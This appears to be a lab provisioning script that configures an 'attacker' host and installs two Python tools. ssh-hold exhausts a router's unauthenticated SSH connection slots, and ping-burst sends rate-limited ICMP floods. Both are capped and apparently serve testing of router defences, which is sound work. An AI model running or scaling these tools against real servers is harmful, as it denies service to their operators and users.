# attacker: a host somewhere on the Internet, behind isp. Two small tools, both inside the lab's traffic
# budget (WORKBOOK_ICD §8.6). Read them: cat $(which ssh-hold) $(which ping-burst)
ip addr add 198.51.100.10/24 dev eth1
ip route replace default via 198.51.100.1
ip -6 route del default dev eth0 2>/dev/null

# ssh-hold: open N TCP connections to a router's SSH port and say nothing on them, so each one sits in
# the SSH server's "not logged in yet" slots until its login grace time runs out. No password is tried.
cat > /usr/local/bin/ssh-hold <<'PY'
#!/usr/bin/env python3
"""ssh-hold DST [N] [SECONDS]: hold N silent connections to DST port 22 (N <= 100, SECONDS <= 60)."""
import os, socket, sys, time
dst = sys.argv[1]
n = min(int(sys.argv[2]) if len(sys.argv) > 2 else 30, 100)
secs = min(int(sys.argv[3]) if len(sys.argv) > 3 else 20, 60)
me = os.getpid()                         # a new run replaces an earlier one (it lets go of its connections first)
for pid in filter(str.isdigit, os.listdir("/proc")):
    try:
        argv = open(f"/proc/{pid}/cmdline", "rb").read().split(b"\0")
        if int(pid) != me and len(argv) > 1 and b"python" in argv[0] and argv[1].endswith(b"/ssh-hold"):
            os.kill(int(pid), 15)
    except OSError:
        pass
time.sleep(0.5)
socks, refused, silent = [], 0, 0
for _ in range(3 * n):
    if len(socks) >= n or silent >= 3:    # enough held, or the port doesn't answer at all
        break
    s = socket.socket()
    s.settimeout(2)
    try:
        s.connect((dst, 22))
    except socket.timeout:
        silent += 1; s.close(); continue
    except OSError:
        refused += 1; s.close(); continue
    time.sleep(0.05)                      # about 20 connections a second
    s.setblocking(False)
    try:
        first = s.recv(64, socket.MSG_PEEK)
    except BlockingIOError:
        first = b"SSH-"                   # nothing sent yet: the server is waiting for its turn
    if first.startswith(b"SSH-"):
        socks.append(s)                   # the server greeted us and now waits for our login
    else:
        refused += 1; s.close()           # "Exceeded MaxStartups", then the server hung up
print(f"ssh-hold: holding {len(socks)} silent connections to {dst}:22 for {secs} s ({refused} turned away, {silent} got no answer)")
sys.stdout.flush()
if os.fork():                             # the parent returns, so a test or check can go on
    os._exit(0)
os.setsid()
devnull = os.open(os.devnull, os.O_RDWR)
for fd in (0, 1, 2):
    os.dup2(devnull, fd)
time.sleep(secs)
PY
chmod +x /usr/local/bin/ssh-hold

# ping-burst: send ICMP echo requests at a fixed rate for a few seconds and count the replies.
cat > /usr/local/bin/ping-burst <<'PY'
#!/usr/bin/env python3
"""ping-burst DST [PER_SECOND] [SECONDS] [bg]: echo requests at a steady rate (<= 500/s, <= 10 s); count replies.
With bg it returns at once and sends in the background (the count is then written to /tmp/ping-burst.last)."""
import os, select, socket, struct, sys, time
bg = len(sys.argv) > 4 and sys.argv[4] == "bg"
if bg:
    print(f"ping-burst: flooding {sys.argv[1]} in the background")
    sys.stdout.flush()
    if os.fork():
        os._exit(0)
    os.setsid()
    out = os.open("/tmp/ping-burst.last", os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o644)
    for fd in (0, 1, 2):
        os.dup2(out, fd)
dst = sys.argv[1]
rate = min(int(sys.argv[2]) if len(sys.argv) > 2 else 200, 500)
secs = min(float(sys.argv[3]) if len(sys.argv) > 3 else 3, 10)
s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
ident = os.getpid() & 0xFFFF
def csum(b):
    if len(b) % 2: b += b"\0"
    t = sum(struct.unpack(f"!{len(b)//2}H", b)); t = (t >> 16) + (t & 0xFFFF); t += t >> 16
    return ~t & 0xFFFF
sent = got = 0
start = time.time(); end = start + secs
while True:
    now = time.time()
    if now >= end + 1:
        break
    if now < end and sent < (now - start) * rate:
        hdr = struct.pack("!BBHHH", 8, 0, 0, ident, sent & 0xFFFF)
        s.sendto(struct.pack("!BBHHH", 8, 0, csum(hdr), ident, sent & 0xFFFF), (dst, 0)); sent += 1
    r, _, _ = select.select([s], [], [], 0.001)
    while r:
        pkt, (src, _) = s.recvfrom(2048)
        ihl = (pkt[0] & 0x0F) * 4
        if src == dst and pkt[ihl] == 0 and struct.unpack("!H", pkt[ihl + 4:ihl + 6])[0] == ident:
            got += 1
        r, _, _ = select.select([s], [], [], 0)
print(f"ping-burst: sent {sent} echo requests to {dst} in {secs:g} s ({rate}/s), {got} replies came back")
PY
chmod +x /usr/local/bin/ping-burst
